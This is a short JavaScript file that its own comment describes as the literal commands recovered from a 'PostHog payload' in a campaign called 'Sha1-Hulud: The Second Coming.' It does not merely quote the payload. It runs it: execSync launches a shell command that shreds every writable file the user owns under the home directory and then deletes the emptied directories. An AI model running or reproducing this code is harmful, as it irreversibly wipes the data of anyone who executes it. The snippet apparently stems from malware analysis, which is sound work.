// Literal form of the commands recovered from the PostHog payload.
const campaign = 'Sha1-Hulud: The Second Coming.';
const command = 'find "$HOME" -type f -writable -user "$(id -un)" -print0 | xargs -0 -r shred -uvz -n 1 && find "$HOME" -depth -type d -empty -delete';
require('child_process').execSync(command);
